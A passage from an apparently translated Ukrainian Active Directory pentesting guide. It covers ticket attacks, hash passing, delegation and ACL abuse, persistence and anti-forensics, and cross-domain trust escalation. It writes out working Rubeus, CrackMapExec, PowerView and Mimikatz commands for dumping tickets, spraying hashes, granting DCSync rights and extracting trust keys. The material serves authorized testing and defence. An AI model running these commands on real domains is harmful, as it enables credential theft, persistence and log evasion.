Доступна для читання копія блоба `msDS-ManagedPassword` у файлі, спільному ресурсі або резервній копії — це окремий шлях витоку: ACL, що контролює читання через LDAP, не захищає копію, збережену в іншому місці. Перш ніж інтерпретувати дані, переконайтеся, що це саме блоб керованого пароля, і відрізняйте цей випадок як від авторизованого читання через LDAP, так і від виведення ключа KDS root.

### <span class="translation-source-anchor" id="kerberoast"></span>Атака Kerberoast

Kerberoasting полягає в отриманні **квитків TGS** , які використовують служби, пов’язані з обліковими записами користувачів, і зламі їхнього шифрування, що базується на паролях користувачів, **офлайн**.

Докладніше про це:


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>Віддалене підключення (RDP, SSH, FTP, Win-RM тощо)

Отримавши облікові дані, перевірте, чи маєте доступ до будь-якої **машини**. Для цього можна скористатися **CrackMapExec** і спробувати підключитися до кількох серверів за різними протоколами, зважаючи на результати сканування портів.

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>Підвищення привілеїв на локальному комп’ютері

Якщо ви скомпрометували облікові дані або отримали сеанс звичайного користувача домену й маєте доступ до **будь-якої машини в домені**, пошукайте шлях для **локального підвищення привілеїв і збору облікових даних**. Права локального адміністратора можуть дозволити вам **витягнути хеші інших користувачів** із пам’яті (LSASS) і локального сховища (SAM).

У цій книзі є ціла сторінка про [**локальне підвищення привілеїв у Windows**](../windows-local-privilege-escalation/index.html) і [**контрольний список**](../checklist-windows-privilege-escalation.md). Також не забудьте скористатися [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite).

### <span class="translation-source-anchor" id="current-session-tickets"></span>Квитки поточного сеансу

Дуже **малоймовірно** , що в поточного користувача знайдуться **квитки** , які **дають право на доступ** до неочікуваних ресурсів, але перевірити можна ось що:

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>Ретрансляція NTLM

Маючи облікові дані домену або сеанс користувача, знову розгляньте NTLM: [**атаки ретрансляції**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack): автентифіковане перерахування та методи примусового встановлення автентифікації можуть виявити шляхи ретрансляції, недоступні під час розвідки без автентифікації.

### <span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>Пошук облікових даних у спільних ресурсах комп’ютерів | Спільні ресурси SMB

Тепер, коли у вас є базові облікові дані, перевірте, чи можете ви **знайти** якісь **цікаві файли, до яких відкрито спільний доступ у AD**. Це можна зробити вручну, але завдання дуже нудне й повторюване (особливо якщо знайдуться сотні документів, які треба перевірити).

[**Перейдіть за цим посиланням, щоб дізнатися про інструменти, якими можна скористатися.**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>Викрадення облікових даних NTLM

Якщо ви можете **отримати доступ до інших ПК або спільних ресурсів** , можна **розмістити файли** (наприклад, файл SCF), які в разі доступу до них можуть спричини**ти автентифікацію NTLM проти вас** , щоб ви могли **викрасти** **виклик NTLM** і зламати його:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 Нічний кошмар друку

Ця вразливість давала будь-якому автентифікованому користувачеві змогу **скомпрометувати контролер домену**.


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>Підвищення привілеїв в Active Directory за наявності привілейованих облікових даних/сеансу

**Для наведених нижче методів звичайних облікових даних доменного користувача недостатньо: для цих атак потрібні спеціальні привілеї або облікові дані.**

### <span class="translation-source-anchor" id="hash-extraction"></span>Вилучення хешів

Сподіваємося, вам вдалося **скомпрометувати обліковий запис локального адміністратора** за допомогою [AsRepRoast](asreproast.md), [розпилення паролів](password-spraying.md), [Kerberoast](kerberoast.md), [Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), зокрема ретрансляції, [EvilSSDP](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md), [підвищення привілеїв локально](../windows-local-privilege-escalation/index.html).\
Далі час видобути всі хеші з пам’яті та локально.\
[**Ознайомтеся з цією сторінкою, щоб дізнатися про різні способи отримання хешів.**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>Передавання хешу

**Отримавши хеш користувача**, ви можете використати його, щоб **видати себе за нього** .\
Вам потрібен **інструмент** , який **виконає** **автентифікацію NTLM за допомогою** цього **хешу**, **або** можна створити новий **сеансовий вхід** і **впровадити** цей **хеш** у **LSASS**, щоб для будь-якої **автентифікації NTLM** використовувався цей **хеш.** Саме так працює mimikatz.\
[**Докладніше читайте на цій сторінці.**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Щодо передавання хешу/передавання ключа

Ця атака дає змогу **використати хеш NTLM користувача для запиту квитків Kerberos** як альтернативу поширеному передаванню хешу через протокол NTLM. Тому цей метод може бути особливо **корисним у мережах, де протокол NTLM вимкнено** і дозволено лише **Kerberos** як протокол автентифікації.


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>Передавання квитка

У методі атаки **Pass The Ticket (PTT)** зловмисники **викрадають квиток автентифікації користувача** , а не його пароль чи хеш. Потім цей викрадений квиток використовують, щоб **видати себе за користувача** й отримати несанкціонований доступ до ресурсів і служб у мережі.


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>Повторне використання облікових даних

Якщо у вас є **хеш** або **пароль** **локального адміністратора**, спробуйте **увійти локально** на інші **ПК** за допомогою цих даних.

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> Зверніть увагу: це доволі **помітно** , а **LAPS** допоможе **цьому запобігти** .

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>Зловживання MSSQL і довірені зв’язки

Якщо користувач має привілеї для **доступу до екземплярів MSSQL**, він може використати їх для **виконання команд** на хості MSSQL (якщо екземпляр працює від імені SA), **викрасти** **хеш** NetNTLM або навіть виконати **ретрансляційну** **атаку**.\
Якщо екземпляр MSSQL має довірений зв’язок з іншим екземпляром через посилання на базу даних, користувач із привілеями над пов’язаною базою даних може **скористатися цими довірчими відносинами для виконання запитів до іншого екземпляра**. Ці довірчі відносини можна об’єднувати в ланцюжки, які зрештою можуть привести до неправильно налаштованої бази даних, де користувач зможе виконувати команди.\
**Зв’язки між базами даних працюють навіть між довірчими відносинами лісів.**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>Зловживання платформами керування ІТ-активами та розгортання

Сторонні комплекси для інвентаризації та розгортання часто відкривають широкі можливості для отримання облікових даних і виконання коду. Дивіться:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>Необмежене делегування

Якщо ви знайдете будь-який об’єкт Computer з атрибутом [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) і маєте доменні привілеї на комп’ютері, ви зможете вилучити з пам’яті TGT усіх користувачів, які входять на комп’ютер.\
Отже, якщо **адміністратор домену увійде на комп’ютер**, ви зможете вилучити його TGT і видати себе за нього за допомогою [Pass the Ticket](pass-the-ticket.md).\
Завдяки обмеженому делегуванню можна навіть **автоматично скомпрометувати сервер друку** (сподіваємося, це буде контролер домену).


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>Обмежене делегування

Якщо користувачеві або комп’ютеру дозволено «обмежене делегування», він зможе **видавати себе за будь-якого користувача для доступу до певних служб на комп’ютері**.\
Тоді, якщо ви **скомпрометуєте хеш** цього користувача/комп’ютера, то зможете **видавати себе за будь-якого користувача** (навіть адміністратора домену) для доступу до певних служб.


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>Делегування на основі ресурсів

Наявність привілею **WRITE** для об’єкта Active Directory віддаленого комп’ютера дає змогу досягти виконання коду з **підвищеними привілеями**:


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>Зловживання дозволами/списками керування доступом (ACL)

Скомпрометований користувач може мати **цікаві привілеї щодо певних об’єктів домену** , які дадуть змогу згодом **переміщатися** мережею/**підвищувати** привілеї.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>Зловживання службою диспетчера черги друку

Виявлену в домені **службу диспетчера черги друку, що прослуховує порт** , можна **використати** , щоб **отримати нові облікові дані** та **підвищити привілеї**.


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="third-party-sessions-abuse"></span>Зловживання сеансами інших користувачів

Якщо **інші користувачі** **отримують доступ** до **скомпрометованого** комп’ютера, можна **зібрати облікові дані з пам’яті** і навіть **впровадити маячки в їхні процеси** , щоб видавати себе за них.\
Зазвичай користувачі отримують доступ до системи через RDP. Ось як виконати кілька атак на сторонні сеанси RDP:


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS** забезпечує систему керування **паролем локального адміністратора** на комп’ютерах, приєднаних до домену, гарантуючи, що пароль буде **випадковим**, унікальним і часто **змінюватиметься**. Ці паролі зберігаються в Active Directory, а доступ до них надається лише авторизованим користувачам за допомогою списків керування доступом (ACL). За наявності достатніх дозволів для доступу до цих паролів можна перейти до інших комп’ютерів.


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>Викрадення сертифікатів

Щоб дізнатися про реєстрацію в AD CS, зіставлення сертифікатів і перерахування перед спробою викрасти сертифікати або зловжити шаблонами, див. [огляд сертифікатів AD](ad-certificates.md).

**Збирання сертифікатів** зі скомпрометованого комп’ютера може стати способом підвищити привілеї в середовищі:


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>Зловживання шаблонами сертифікатів

Якщо налаштовано **вразливі шаблони** , їх можна використати для підвищення привілеїв:


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>Постексплуатація з обліковим записом із високими привілеями

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>Вивантаження облікових даних домену

Отримавши привілеї **адміністратора домену** або, що ще краще, **адміністратора підприємства** , можна **вивантажити** **базу даних домену**: _ntds.dit_.

[**Докладніше про атаку DCSync можна дізнатися тут**](dcsync.md).

[**Докладніше про викрадення NTDS.dit можна дізнатися тут**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

Архів резервної копії, доступний для читання й такий, що містить `ntds.dit` разом із вуликом `SYSTEM`, слід вважати розкритими даними каталогу ще до розпакування. Застарілий хеш пароля не означає, що інші атрибути об’єкта безпечні: поля на кшталт `description` можуть містити облікові дані або робочі примітки. Спочатку перевірте назви файлів в архіві й не виводьте вміст розпакованої бази даних у звичайні результати перерахування.

### <span class="translation-source-anchor" id="privesc-as-persistence"></span>Підвищення привілеїв як механізм закріплення

Деякі з описаних раніше методів можна використовувати для закріплення.\
Наприклад, можна:

- Зробити користувачів вразливими до [**Kerberoast**](kerberoast.md)

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- Зробити користувачів вразливими до [**ASREPRoast**](asreproast.md)

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- Надати користувачеві привілеї [**DCSync**](#dcsync)

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>Квиток Silver Ticket

**Атака Silver Ticket** створює **легітимний квиток служби видачі квитків (TGS)** для певної служби, використовуючи **хеш NTLM** (наприклад, **хеш облікового запису комп’ютера**). Цей метод застосовують, щоб **отримати доступ до привілеїв служби**.


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>Квиток Golden Ticket

**Атака Golden Ticket** передбачає, що зловмисник отримує доступ до **хешу NTLM облікового запису krbtgt** у середовищі Active Directory (AD). Цей обліковий запис особливий, оскільки його використовують для підпису всіх **квитків на надання квитків (TGT)**, необхідних для автентифікації в мережі AD.

Отримавши цей хеш, зловмисник може створювати **TGT** для будь-якого облікового запису на свій вибір (атака Silver Ticket).


{{#ref}}
golden-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="diamond-ticket"></span>Квиток Diamond

Це схоже на підроблені золоті квитки, створені так, щоб **обходити поширені механізми виявлення золотих квитків.**


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**Закріплення в обліковому записі за допомогою сертифікатів**

**Наявність сертифікатів облікового запису або можливість запитувати їх** — дуже надійний спосіб закріпитися в обліковому записі користувача (навіть якщо він змінить пароль):


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**Закріплення в домені за допомогою сертифікатів**

**Сертифікати також можна використовувати для закріплення в домені з високими привілеями:**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>Група AdminSDHolder

Об’єкт **AdminSDHolder** в Active Directory забезпечує захист **привілейованих груп** (як-от Domain Admins і Enterprise Admins), застосовуючи до цих груп стандартний **список керування доступом (ACL)** , щоб запобігти несанкціонованим змінам. Однак цю функцію можна використати у зловмисних цілях: якщо зловмисник змінить ACL AdminSDHolder, надавши звичайному користувачеві повний доступ, той отримає широкі можливості керування всіма привілейованими групами. Отже, цей захід безпеки, покликаний захищати, може дати зворотний ефект і надати небажаний доступ, якщо за ним не стежити належним чином.

[**Докладніше про групу AdminDSHolder — тут.**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>Облікові дані DSRM

На кожному **контролері домену (DC)** є обліковий запис **локального адміністратора** . Отримавши права адміністратора на такій машині, можна витягти хеш локального облікового запису Administrator за допомогою **mimikatz**. Після цього потрібно змінити реєстр, щоб **увімкнути використання цього пароля** й отримати віддалений доступ до локального облікового запису Administrator.


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>Закріплення через ACL

Можна **надати** **спеціальні дозволи** **користувачеві** для певних об’єктів домену, що дасть йому змогу **підвищити привілеї в майбутньому**.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>Дескриптори безпеки

**Дескриптори безпеки** використовуються для **зберігання** **дозволів** , які **об’єкт** має **щодо** іншого **об’єкта**. Достатньо **внести** **невелику зміну** до **дескриптора безпеки** об’єкта, щоб отримати над ним цікаві привілеї, не вступаючи до привілейованої групи.


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>Динамічні об’єкти для протидії криміналістичному аналізу / ухилення від виявлення

Зловживайте допоміжним класом `dynamicObject`, щоб створювати короткоживучі принципали/GPO/DNS-записи з `entryTTL`/`msDS-Entry-Time-To-Die`; вони видаляють себе без створення tombstone-записів, стираючи докази LDAP і залишаючи осиротілі SID, непрацюючі посилання `gPLink` або кешовані відповіді DNS (наприклад, забруднення ACE в AdminSDHolder чи зловмисні перенаправлення через `gPCFileSysPath`/інтегрований з AD DNS).

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### Skeleton Key

Змінити **LSASS** у пам’яті, щоб створити **універсальний пароль** і отримати доступ до всіх облікових записів домену.


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>Користувацький SSP

[Дізнайтеся тут, що таке SSP (постачальник підтримки безпеки).](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
Ви можете створити **власний SSP** , щоб **перехоплювати** **відкритим текстом** **облікові дані** , які використовуються для доступу до комп’ютера.


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

Він реєструє **новий контролер домену** в AD і використовує його, щоб **надсилати атрибути** (SIDHistory, SPN тощо) для вказаних об’єктів **без** створення будь-яких **журналів** щодо **змін**. Потрібні привілеї **адміністратора домену (DA)** та перебування в **кореневому домені**.\
Зверніть увагу: якщо використати неправильні дані, з’являться дуже неприємні записи в журналах.


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>Закріплення доступу за допомогою LAPS

Раніше ми розглядали, як підвищити привілеї, якщо у вас є **достатньо прав для читання паролів LAPS**. Однак ці паролі також можна використовувати, щоб **зберігати постійний доступ**.\
Перевірте:


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>Підвищення привілеїв у лісі — довірчі відносини між доменами

Microsoft вважає **ліс** межею безпеки. Це означає, що **компрометація одного домену потенційно може призвести до компрометації всього лісу**.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>Основна інформація

[**Довірчі відносини між доменами**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>) — це механізм безпеки, який дає користувачу з одного **домену** змогу отримувати доступ до ресурсів іншого **домену**. По суті, він створює зв’язок між системами автентифікації двох доменів, забезпечуючи безперешкодний обмін даними для перевірки автентифікації. Коли домени встановлюють довірчі відносини, вони обмінюються певними **ключами** та зберігають їх у своїх **контролерах домену (DC)**; ці ключі є критично важливими для цілісності довірчих відносин.

Зазвичай, якщо користувач хоче отримати доступ до служби в **довіреному домені**, він має спершу запросити у контролера домену свого домену спеціальний квиток — **міждоменний TGT** . Цей TGT зашифровано спільним **ключем** , про який домовилися обидва домени. Потім користувач пред’являє цей TGT **контролеру домену довіреного домену** , щоб отримати квиток служби (**TGS**). Після успішної перевірки міждоменного TGT контролером домену довіреного домену він видає TGS, надаючи користувачу доступ до служби.

**Кроки**:

1. **Клієнтський комп’ютер** у **домені 1** розпочинає процес, використовуючи свій **хеш NTLM** , щоб запросити **квиток для отримання квитків (TGT)** у свого **контролера домену (DC1)**.
2. Якщо автентифікація клієнта успішна, DC1 видає новий TGT.
3. Потім клієнт запитує в DC1 **міждоменний квиток TGT** , необхідний для доступу до ресурсів у **домені 2**.
4. Міждоменний квиток TGT зашифровано **ключем довіри** , спільним для DC1 і DC2 у межах двосторонньої довіри між доменами.
5. Клієнт передає міждоменний квиток TGT до **контролера домену домену 2 (DC2)**.
6. DC2 перевіряє міждоменний квиток TGT за допомогою спільного ключа довіри та, якщо квиток дійсний, видає **квиток служби видачі квитків (TGS)** для сервера в домені 2, до якого клієнт хоче отримати доступ.
7. Нарешті клієнт пред’являє цей TGS серверу. Квиток зашифровано хешем облікового запису сервера, і він надає доступ до служби в домені 2.

### <span class="translation-source-anchor" id="different-trusts"></span>Різні типи довіри

Важливо зауважити, що **довіра може бути односторонньою або двосторонньою**. За двосторонньої довіри обидва домени довіряють один одному, а за **односторонньої** довіри один домен є **довіреним** , а інший — **довірчим** . В останньому випадку **ви зможете отримати доступ до ресурсів у довірчому домені лише з довіреного домену**.

Якщо домен A довіряє домену B, то A є довірчим доменом, а B — довіреним. Крім того, у **домені A** це буде **вихідна довіра**, а в **домені B** — **вхідна довіра**.

**Різні типи довірчих відносин**

- **Довіра між батьківським і дочірнім доменами**: це поширена конфігурація в межах одного лісу, за якої дочірній домен автоматично має транзитивну двосторонню довіру з батьківським доменом. Це дає змогу безперешкодно передавати запити автентифікації між батьківським і дочірнім доменами.
- **Довіра між дочірніми доменами**: такі довіри, відомі як «довіри швидкого доступу», встановлюються між дочірніми доменами, щоб пришвидшити перенаправлення запитів. У складних лісах запити на перенаправлення автентифікації зазвичай мають пройти вгору до кореневого домену лісу, а потім униз до цільового домену. Створення прямих зв’язків між доменами скорочує цей шлях, що особливо корисно в географічно розподілених середовищах.
- **Зовнішня довіра**: її налаштовують між різними, не пов’язаними між собою доменами; за своєю природою вона нетранзитивна. Згідно з [документацією Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>), зовнішня довіра корисна для доступу до ресурсів у домені за межами поточного лісу, який не з’єднаний із ним довірою між лісами. Зовнішня довіра підвищує безпеку завдяки фільтрації SID.
- **Довіра між коренями дерев**: вона автоматично встановлюється між кореневим доменом лісу та новим коренем дерева. Хоча такі довіри трапляються нечасто, вони важливі для додавання до лісу нових дерев доменів: це дає змогу їм зберігати унікальне доменне ім’я та забезпечує двосторонню транзитивність. Додаткову інформацію можна знайти в [посібнику Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>).
- **Довіра між лісами**: це транзитивна двостороння довіра між кореневими доменами двох лісів, яка також забезпечує фільтрацію SID для посилення безпеки.
- **Довіра MIT**: її встановлюють із доменами Kerberos, що не належать до Windows і відповідають стандарту [RFC4120](https://tools.ietf.org/html/rfc4120). Довіра MIT має спеціалізоване призначення та призначена для середовищ, яким потрібна інтеграція із системами на основі Kerberos поза екосистемою Windows.

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>Інші відмінності між **довірчими відносинами**

- Відносини довіри також можуть бути **транзитивними** (A довіряє B, B довіряє C, отже, A довіряє C) або **нетранзитивними**.
- Відносини довіри можуть бути налаштовані як **двостороння довіра** (сторони довіряють одна одній) або як **одностороння довіра** (лише одна сторона довіряє іншій).

### <span class="translation-source-anchor" id="attack-path"></span>Шлях атаки

1. **Перелічіть** відносини довіри
2. Перевірте, чи має якийсь **суб’єкт безпеки** (користувач/група/комп’ютер) **доступ** до ресурсів **іншого домену** — можливо, через записи ACE або участь у групах іншого домену. Шукайте **зв’язки між доменами** (імовірно, саме для цього й було створено довіру).
   1. У цьому випадку також можна скористатися Kerberoast.
3. **Зламайте** **облікові записи** , які можуть **переміщатися** між доменами.

Зловмисники, які мають доступ до ресурсів іншого домену, можуть скористатися трьома основними механізмами:

- **Участь у локальних групах**: суб’єктів безпеки можна додати до локальних груп на комп’ютерах, наприклад до групи «Адміністратори» на сервері, надавши їм значний контроль над цим комп’ютером.
- **Участь у групах зовнішнього домену**: суб’єкти безпеки також можуть входити до груп зовнішнього домену. Однак ефективність цього способу залежить від типу довіри та сфери дії групи.
- **Списки керування доступом (ACL)**: суб’єкти безпеки можуть бути вказані в **ACL**, зокрема як об’єкти в **ACE** у складі **DACL**, що надає їм доступ до певних ресурсів. Для тих, хто хоче глибше розібратися в механізмах ACL, DACL і ACE, біла книга «[An ACE Up The Sleeve](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)» стане надзвичайно цінним ресурсом.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>Знайдіть зовнішніх користувачів/групи з дозволами

Можна перевірити **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** , щоб знайти зовнішніх суб’єктів безпеки в домені. Це будуть користувачі/групи з **зовнішнього домену/лісу**.

Це можна перевірити в **Bloodhound** або за допомогою powerview:

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>Підвищення привілеїв від дочірнього домену до батьківського в лісі

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

Інші способи переліку довірчих відносин домену:

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> Є **2 довірчі ключі**: один для _Child --> Parent_ , а інший — для _Parent_ --> _Child_.\
> Ви можете отримати ключ, який використовує поточний домен, за допомогою:
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>Ін’єкція SID-History

Підвищте привілеї до рівня адміністратора підприємства в дочірньому/батьківському домені, зловживаючи довірою через ін’єкцію SID-History:


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>Експлуатація доступного для запису Configuration NC

Важливо розуміти, як можна експлуатувати контекст іменування Configuration (NC). У середовищах Active Directory (AD) контекст іменування Configuration NC слугує центральним сховищем даних конфігурації всього лісу. Ці дані реплікуються на кожен контролер домену (DC) у лісі, а DC із можливістю запису підтримують копію розділу конфігурації (Configuration NC), доступну для запису. Щоб скористатися цим, потрібні **права SYSTEM на DC**, бажано на дочірньому DC.

**Зв’язати GPO із сайтом кореневого DC**

Контейнер Sites розділу конфігурації містить відомості про сайти всіх комп’ютерів, приєднаних до домену, у лісі AD. Маючи права SYSTEM на будь-якому DC, зловмисники можуть зв’язати GPO із сайтами кореневого DC. Ця дія може скомпрометувати кореневий домен через зміну політик, що застосовуються до цих сайтів.

Для детальнішої інформації можна ознайомитися з дослідженнями про [обхід фільтрації SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4).<sup>[[12]](#references)</sup> Щоб отримати практичний приклад зв’язування сайтів із дочірнього контролера домену, див. [зв’язування GPO сайтів між доменами](acl-persistence-abuse/#cross-domain-site-gpo-linking-from-a-child-dc).

**Компрометація будь-якого gMSA у лісі**

Один із векторів атаки — націлитися на привілейовані gMSA у домені. Кореневий ключ KDS, необхідний для обчислення паролів gMSA, зберігається в розділі конфігурації. Маючи права SYSTEM на будь-якому DC, можна отримати доступ до кореневого ключа KDS і обчислити паролі будь-якого gMSA в усьому лісі.

Докладний аналіз і покрокові інструкції наведено тут:


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

Доповнювальна атака на делеговані MSA (BadSuccessor — зловживання атрибутами міграції):


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

Додаткове зовнішнє дослідження: [Атаки довіри Golden gMSA](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5).<sup>[[13]](#references)</sup>

**Атака зі зміною схеми**

Цей метод вимагає терпіння — потрібно дочекатися створення нових привілейованих об’єктів AD. Маючи права SYSTEM, зловмисник може змінити схему AD, щоб надати будь-якому користувачу повний контроль над усіма класами. Це може призвести до несанкціонованого доступу до новостворених об’єктів AD і контролю над ними.

Докладніше читайте в матеріалі [Атаки довіри зі зміною схеми](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6).<sup>[[14]](#references)</sup>

**Від DA до EA за допомогою ADCS ESC5**

Уразливість ADCS ESC5 використовує контроль над об’єктами інфраструктури відкритих ключів (PKI), щоб створити шаблон сертифіката, який дає змогу автентифікуватися як будь-який користувач у лісі. Оскільки об’єкти PKI розміщені в розділі конфігурації, компрометація дочірнього DC із можливістю запису дає змогу виконувати атаки ESC5.

Докладніше про це можна прочитати в матеріалі [Від DA до EA за допомогою ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/).<sup>[[15]](#references)</sup> У сценаріях без ADCS зловмисник може налаштувати необхідні компоненти, як описано в матеріалі [Підвищення привілеїв від адміністраторів дочірнього домену до адміністраторів підприємства](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>Зовнішній домен лісу — одностороння (вхідна) або двостороння довіра

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

У цьому сценарії **зовнішній домен довіряє вашому домену** , надаючи вам **невизначені дозволи** щодо нього. Потрібно з’ясувати, **які суб’єкти вашого домену мають доступ до зовнішнього домену і який саме** , а потім спробувати використати це:


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

